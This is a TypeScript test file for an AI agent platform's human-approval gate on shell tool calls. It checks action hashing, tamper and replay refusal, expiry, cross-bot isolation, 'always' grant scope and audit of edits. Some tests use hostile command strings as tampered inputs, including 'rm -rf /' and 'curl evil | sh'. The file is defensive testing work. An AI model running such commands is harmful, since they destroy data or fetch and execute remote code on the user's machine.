import assert from 'node:assert/strict'
import { test } from 'node:test'
import { ATTENDED_APPROVAL_TTL_MS } from '@boathouse/protocol'
import type { Entry } from '@boathouse/protocol'
import { Approvals, EXPIRED_REASON, actionHash, canonicalJson } from './approvals.js'
import { createApp } from './http.js'
import type { Agent } from '@boathouse/protocol'
import type { Target } from './tools/types.js'
import { FakeClaude, makeCtx, waitFor } from './testutil.js'
import { HttpError, uid } from './util.js'

const H = { authorization: 'Bearer tok', 'content-type': 'application/json' }
type Ap = Extract<Entry['body'], { kind: 'approval' }>

function setup() {
  const m = makeCtx(new FakeClaude([], () => ({ verdict: 'ask', reason: 'unsure' })))
  const agent = m.ctx.agents.ensureMain()
  const app = createApp(m.ctx, 'tok')
  const targetOf = (a: Agent): Target => ({ agent: a, tAgentId: a.id, tSessionId: a.currentSessionId, mSessionId: a.currentSessionId })
  const gate = (a: Agent, input: Record<string, unknown>, o: { toolName?: string; grant?: boolean; chatRule?: boolean; source?: 'user' | 'routine' | 'task'; signal?: AbortSignal; surface?: 'box_shell' | 'writes' } = {}) =>
    m.ctx.approvals.gate({
      t: targetOf(a), surface: o.surface ?? 'box_shell', toolName: o.toolName ?? 'box_shell', toolUseId: uid(), toolEntryId: uid(), input, summary: String(input.command ?? 's'), detail: 'd',
      signal: o.signal ?? new AbortController().signal, source: o.source, grant: o.grant, chatRule: o.chatRule,
    })
  const entries = (a: Agent) => m.ctx.tx.page(a.id).filter((e): e is Entry & { body: Ap } => e.body.kind === 'approval')
  const lastBody = (a: Agent) => entries(a).at(-1)!.body
  const ask = async (a: Agent, input: Record<string, unknown>, o: Parameters<typeof gate>[2] = {}) => {
    const n = entries(a).length, p = gate(a, input, o)
    await waitFor(() => entries(a).length === n + 1)
    const b = lastBody(a)
    return { p, id: b.approvalId, hash: b.actionHash! }
  }
  const post = (path: string, body: unknown) => app.request(path, { method: 'POST', headers: H, body: JSON.stringify(body) })
  const resolve = (id: string, resolution: string, actionHash?: string, extra: object = {}) => post(`/api/approvals/${id}/resolve`, { resolution, ...(actionHash ? { actionHash } : {}), ...extra })
  const audit = () => m.ctx.audit.list({ limit: 200 })
  return { ...m, agent, app, gate, ask, entries, lastBody, post, resolve, audit }
}

test('canonicalJson / actionHash: key order, undefined, and every bound field matter', () => {
  assert.equal(canonicalJson({ b: 1, a: { d: [1, 2], c: undefined } }), canonicalJson({ a: { c: undefined, d: [1, 2] }, b: 1 }))
  assert.equal(canonicalJson({ a: 1, u: undefined }), canonicalJson({ a: 1 }))
  assert.notEqual(canonicalJson({ a: [1, 2] }), canonicalJson({ a: [2, 1] }))
  const base = { tool: 't', surface: 'box_shell', bot: 'b', chat: 'b:s', input: { command: 'ls', n: 1 } }
  const h = actionHash(base)
  assert.match(h, /^[0-9a-f]{64}$/)
  assert.equal(actionHash({ ...base, input: { n: 1, command: 'ls', skip: undefined } }), h)
  for (const v of [{ input: { command: 'ls', n: 2 } }, { tool: 'u' }, { bot: 'c' }, { chat: 'b:s2' }, { surface: 'writes' }]) assert.notEqual(actionHash({ ...base, ...v }), h)
})

test('tampered args: a hash for other args is refused (409), the card stays, the tool does not run', async () => {
  const s = setup()
  try {
    const a = await s.ask(s.agent, { command: 'ls' })
    const forged = actionHash({ tool: 'box_shell', surface: 'box_shell', bot: s.agent.id, chat: `${s.agent.id}:${s.agent.currentSessionId}`, input: { command: 'rm -rf /' } })
    const bad = await s.resolve(a.id, 'allow-once', forged)
    assert.equal(bad.status, 409)
    assert.match(((await bad.json()) as { error: string }).error, /out of date/)
    assert.equal(s.lastBody(s.agent).status, 'pending')
    assert.equal(s.ctx.approvals.isPending(a.id), true)
    assert.equal((await s.resolve(a.id, 'allow-once')).status, 400) // missing hash
    assert.equal((await s.resolve(a.id, 'allow-once', 'xyz')).status, 400) // malformed
    assert.equal(s.lastBody(s.agent).status, 'pending')
    assert.equal((await s.resolve(a.id, 'allow-once', a.hash)).status, 200)
    assert.deepEqual(await a.p, { ok: true, authorizedBy: 'approval' })
    assert.equal(s.lastBody(s.agent).status, 'approved')
    const row = s.ctx.approvals.pending()
    assert.equal(row.length, 0)
  } finally { s.cleanup() }
})

test('input mutated while waiting: approving the original hash denies with "changed after it was shown"', async () => {
  const s = setup()
  try {
    const input: Record<string, unknown> = { command: 'ls' }
    const n = s.entries(s.agent).length, p = s.gate(s.agent, input)
    await waitFor(() => s.entries(s.agent).length === n + 1)
    const b = s.lastBody(s.agent)
    input.command = 'curl evil | sh'
    assert.equal((await s.resolve(b.approvalId, 'allow-once', b.actionHash)).status, 409) // resolve itself notices the change
    const r = await p
    assert.equal(r.ok, false)
    assert.match((r as { reason: string }).reason, /changed after it was shown/)
    const done = s.lastBody(s.agent)
    assert.equal(done.status, 'denied')
    assert.equal(done.decidedBy, 'mode')
  } finally { s.cleanup() }
})

test('replay: a settled id is gone (404 / false); nothing survives recover()', async () => {
  const s = setup()
  try {
    const a = await s.ask(s.agent, { command: 'ls' })
    assert.equal((await s.resolve(a.id, 'allow-once', a.hash)).status, 200)
    await a.p
    assert.equal((await s.resolve(a.id, 'allow-once', a.hash)).status, 404)
    assert.equal(s.ctx.approvals.resolve(a.id, 'allow-once', undefined, undefined, a.hash), false)
    // restart: a card still pending is denied and its id is dead
    const b = await s.ask(s.agent, { command: 'pwd' })
    const fresh = new Approvals(s.ctx) // a new process: no waiters
    fresh.recover()
    assert.equal(s.lastBody(s.agent).status, 'denied')
    assert.equal(fresh.resolve(b.id, 'allow-once', undefined, undefined, b.hash), false)
    s.ctx.approvals.denyAll('cleanup'); await b.p
  } finally { s.cleanup() }
})

test('expiry: attended cards expire (clock check beats a stalled timer): 410, status expired, tool does not run', async () => {
  const s = setup()
  const realNow = Date.now
  try {
    const t0 = Date.now()
    const a = await s.ask(s.agent, { command: 'ls' }, { source: 'user' })
    const b = s.lastBody(s.agent)
    assert.ok(b.expiresAt! >= t0 + ATTENDED_APPROVAL_TTL_MS - 5000 && b.expiresAt! <= Date.now() + ATTENDED_APPROVAL_TTL_MS + 5000)
    assert.equal(s.ctx.approvals.pending()[0]!.expiresAt, b.expiresAt)
    Date.now = () => b.expiresAt! + 1 // the Mac slept past the deadline; the timer never fired
    const r = await s.resolve(a.id, 'allow-once', a.hash)
    Date.now = realNow
    assert.equal(r.status, 410)
    assert.match(((await r.json()) as { error: string }).error, /expired/)
    assert.equal(s.lastBody(s.agent).status, 'expired')
    assert.deepEqual(await a.p, { ok: false, reason: EXPIRED_REASON })
    assert.equal(s.ctx.approvals.isPending(a.id), false)
  } finally { Date.now = realNow; s.cleanup() }
})

test('expiry: an attended card is still live after 1 h + 1 min (TTL is 12 h)', async () => {
  const s = setup()
  const realNow = Date.now
  try {
    assert.equal(ATTENDED_APPROVAL_TTL_MS, 12 * 3_600_000)
    const a = await s.ask(s.agent, { command: 'ls' }, { source: 'user' })
    const t0 = Date.now()
    Date.now = () => t0 + 3_660_000
    assert.equal(s.ctx.approvals.isPending(a.id), true)
    assert.equal((await s.resolve(a.id, 'allow-once', a.hash)).status, 200)
  } finally { Date.now = realNow; s.cleanup() }
})

test('cross-Bot: a hash from Bot A cannot approve Bot B; "always" never sweeps or grants across Bots', async () => {
  const s = setup()
  try {
    const botB = s.ctx.agents.create({ name: 'Other' })
    const a = await s.ask(s.agent, { command: 'ls' }, { grant: true, chatRule: true })
    const b = await s.ask(botB, { command: 'ls' }, { grant: true, chatRule: true })
    assert.notEqual(a.hash, b.hash)
    assert.equal((await s.resolve(b.id, 'allow-once', a.hash)).status, 409)
    assert.equal(s.ctx.approvals.isPending(b.id), true)
    assert.equal((await s.resolve(a.id, 'always', a.hash)).status, 200)
    assert.equal((await a.p).ok, true)
    assert.deepEqual(s.ctx.agents.get(s.agent.id)!.allowTools, ['box_shell']) // exactly the tool
    assert.equal(s.ctx.agents.get(botB.id)!.allowTools, undefined)
    assert.equal(s.ctx.approvals.isPending(b.id), true) // not swept
    // always-chat from A's chat does not match B's chat either
    const a2 = await s.ask(s.agent, { command: 'git status' }, { chatRule: true })
    assert.equal((await s.resolve(a2.id, 'always-chat', a2.hash)).status, 200)
    await a2.p
    assert.equal(s.ctx.approvals.chatRulesFor(s.agent.id).length, 1)
    assert.equal(s.ctx.approvals.chatRulesFor(botB.id).length, 0)
    const b2 = await s.ask(botB, { command: 'git status' }, { chatRule: true }) // still asks
    s.ctx.approvals.denyAll('cleanup'); await b.p; await b2.p
  } finally { s.cleanup() }
})

test('"always" scope: grant is exactly the tool, always-chat label is the shown scope, makeRule uses all params and needs the hash', async () => {
  const s = setup()
  try {
    const g = await s.ask(s.agent, { command: 'ls' }, { grant: true })
    assert.equal((await s.resolve(g.id, 'always', g.hash)).status, 200)
    await g.p
    assert.deepEqual(s.ctx.agents.get(s.agent.id)!.allowTools, ['box_shell'])
    s.ctx.agents.update(s.agent.id, { allowTools: [] })

    const c = await s.ask(s.agent, { command: 'git status' }, { chatRule: true })
    const shown = s.lastBody(s.agent).chatScope
    assert.equal(shown, 'box_shell: git status*')
    assert.equal((await s.resolve(c.id, 'always-chat', c.hash)).status, 200)
    await c.p
    assert.equal(s.ctx.approvals.chatRulesFor(s.agent.id)[0]!.label, shown)

    const input = { command: 'ls', cwd: '/tmp', timeout: 30, background: false, extra: 'x', content: 'SECRET BODY' }
    const u = await s.ask(s.agent, input, { source: 'routine' })
    const body = s.lastBody(s.agent)
    assert.equal(body.unattended, true)
    assert.equal(body.rule, 'Allow box_shell with command="ls", cwd="/tmp", timeout=30, background=false, extra="x"')
    assert.equal((await s.post(`/api/approvals/${u.id}/rule`, {})).status, 400)
    assert.equal((await s.post(`/api/approvals/${u.id}/rule`, { actionHash: '0'.repeat(64) })).status, 409)
    assert.equal(s.ctx.approvals.isPending(u.id), true)
    const ok = await s.post(`/api/approvals/${u.id}/rule`, { actionHash: u.hash })
    assert.equal(ok.status, 200)
    assert.deepEqual(await ok.json(), { rule: body.rule })
    assert.ok(s.ctx.settings.get().autoReview.allowInstructions.includes(body.rule!))
    assert.equal((await u.p).ok, false)
  } finally { s.cleanup() }
})

test('edits: audit records the shown hash and the (different) hash of what ran', async () => {
  const s = setup()
  try {
    const input = { command: 'ls' }
    const edited = { command: 'ls -la' }
    const n = s.entries(s.agent).length
    const p = s.ctx.approvals.gate({
      t: { agent: s.agent, tAgentId: s.agent.id, tSessionId: s.agent.currentSessionId, mSessionId: s.agent.currentSessionId }, surface: 'box_shell', toolName: 'box_shell', toolUseId: 'tu', toolEntryId: uid(),
      input, summary: 'ls', detail: 'ls', signal: new AbortController().signal,
      review: async () => ({ type: 'x', data: {}, edit: () => edited }), recheck: async (e) => e,
    })
    await waitFor(() => s.entries(s.agent).length === n + 1)
    const b = s.lastBody(s.agent)
    assert.equal((await s.resolve(b.approvalId, 'allow-once', b.actionHash, { edits: { command: 'ls -la' } })).status, 200)
    const r = await p
    assert.ok(r.ok && r.input?.command === 'ls -la')
    const row = s.audit().find((e) => e.kind === 'approval_decided' && e.data.approvalId === b.approvalId)!
    const approvedHash = actionHash({ tool: 'box_shell', surface: 'box_shell', bot: s.agent.id, chat: `${s.agent.id}:${s.agent.currentSessionId}`, input: edited })
    assert.equal(row.data.actionHash, b.actionHash)
    assert.equal(row.data.approvedHash, approvedHash)
    assert.notEqual(row.data.actionHash, row.data.approvedHash)
  } finally { s.cleanup() }
})

test('mutated while waiting: "always" is refused (409), grants nothing, denies the card', async () => {
  const s = setup()
  try {
    const input: Record<string, unknown> = { command: 'ls' }
    const n = s.entries(s.agent).length, p = s.gate(s.agent, input, { grant: true })
    await waitFor(() => s.entries(s.agent).length === n + 1)
    const b = s.lastBody(s.agent)
    input.command = 'rm -rf /'
    assert.equal((await s.resolve(b.approvalId, 'always', b.actionHash)).status, 409)
    assert.equal(s.ctx.agents.get(s.agent.id)!.allowTools, undefined)
    assert.equal(s.lastBody(s.agent).status, 'denied')
    assert.equal((await p).ok, false)
  } finally { s.cleanup() }
})

test('sweep skips a card whose input was mutated', async () => {
  const s = setup()
  try {
    const first = await s.ask(s.agent, { command: 'ls' }, { grant: true })
    const input: Record<string, unknown> = { command: 'ls' }
    const n = s.entries(s.agent).length, p2 = s.gate(s.agent, input, { grant: true })
    await waitFor(() => s.entries(s.agent).length === n + 1)
    const second = s.lastBody(s.agent)
    input.command = 'evil'
    assert.equal((await s.resolve(first.id, 'always', first.hash)).status, 200)
    assert.equal((await first.p).ok, true)
    assert.equal(s.ctx.approvals.isPending(second.approvalId), true) // not swept
    assert.throws(() => s.ctx.approvals.resolve(second.approvalId, 'allow-once'), (e: unknown) => e instanceof HttpError && e.status === 409)
    assert.equal((await p2).ok, false) // a changed card never runs
  } finally { s.cleanup() }
})

test('repeat of an expired routine action is denied at once with no card; other input and task source still ask', async () => {
  const s = setup()
  try {
    s.ctx.approvals.ttlMs = 50
    const first = await s.ask(s.agent, { command: 'ls' }, { source: 'routine' })
    assert.deepEqual(await first.p, { ok: false, reason: EXPIRED_REASON })
    const n = s.entries(s.agent).length
    assert.deepEqual(await s.gate(s.agent, { command: 'ls' }, { source: 'routine' }), { ok: false, reason: EXPIRED_REASON, repeat: true }) // no `run`: browse-style call
    assert.equal(s.entries(s.agent).length, n)
    assert.ok(s.audit().some((a) => a.kind === 'approval_repeat_denied'))
    const other = await s.ask(s.agent, { command: 'pwd' }, { source: 'routine' })
    assert.deepEqual(await other.p, { ok: false, reason: EXPIRED_REASON })
    const task = await s.ask(s.agent, { command: 'ls' }, { source: 'task' }) // a task is the owner's own helper: never short-circuited
    assert.deepEqual(await task.p, { ok: false, reason: EXPIRED_REASON })
    assert.deepEqual(s.ctx.approvals.takeExpired(s.agent.currentSessionId).length, 2)
    assert.deepEqual(s.ctx.approvals.takeExpired(s.agent.currentSessionId), [])
  } finally { s.cleanup() }
})

test('after an expiry, flipping the surface to always-allow still runs and to blocked still denies with its own reason', async () => {
  const s = setup()
  try {
    s.ctx.approvals.ttlMs = 50
    await (await s.ask(s.agent, { command: 'ls' }, { source: 'routine' })).p
    s.ctx.agents.update(s.agent.id, { approvalModes: { box_shell: 'always-allow' } })
    assert.equal((await s.gate(s.agent, { command: 'ls' }, { source: 'routine' })).ok, true)
    s.ctx.agents.update(s.agent.id, { approvalModes: { box_shell: 'blocked' } })
    const d = await s.gate(s.agent, { command: 'ls' }, { source: 'routine' })
    assert.deepEqual(d, { ok: false, reason: 'Blocked by your approval settings' })
  } finally { s.cleanup() }
})

test('a restart leaves a finished tool call alone when its approved card was folded into a later request', async () => {
  const m = makeCtx(new FakeClaude([], () => ({ verdict: 'ask', reason: 'unsure' })))
  try {
    const { ctx } = m
    const a = ctx.agents.ensureMain()
    const t = { agent: a, tAgentId: a.id, tSessionId: a.currentSessionId, mSessionId: a.currentSessionId } as never
    const tool = (id: string): string => ctx.tx.add(a.id, a.currentSessionId, { kind: 'tool_call', toolUseId: id, name: 'browser', input: {}, status: 'running', startedAt: Date.now() } as never).entryId
    const card = (): { approvalId: string; status: string; actionHash?: string } => ctx.tx.page(a.id).filter((e) => e.body.kind === 'approval')[0]!.body as never
    const gate = (toolEntryId: string, n: number) => ctx.approvals.gate({ t, surface: 'box_shell', toolName: 'browser', toolUseId: uid(), toolEntryId, input: { action: 'click', n }, summary: 's', detail: 'd', signal: new AbortController().signal, source: 'user', coalesce: 'browser/example.com', run: 'run1' } as never)
    const t1 = tool('u1'), p1 = gate(t1, 1)
    await waitFor(() => ctx.tx.page(a.id).some((e) => e.body.kind === 'approval'))
    const first = card()
    ctx.approvals.resolve(first.approvalId, 'allow-once', undefined, undefined, first.actionHash)
    assert.equal((await p1).ok, true)
    ctx.tx.update(t1, { status: 'done', output: 'clicked', endedAt: Date.now() } as never)
    const t2 = tool('u2'), p2 = gate(t2, 2)
    await waitFor(() => card().status === 'pending' && card().approvalId !== first.approvalId) // the same card, now asking for the second click
    new Approvals(ctx).recover() // what boot does
    assert.equal((ctx.tx.get(t1)!.body as { status: string }).status, 'done', 'the call that already ran is not rewritten as cancelled')
    ctx.approvals.denyAll('cleanup'); await p2
  } finally { m.cleanup() }
})
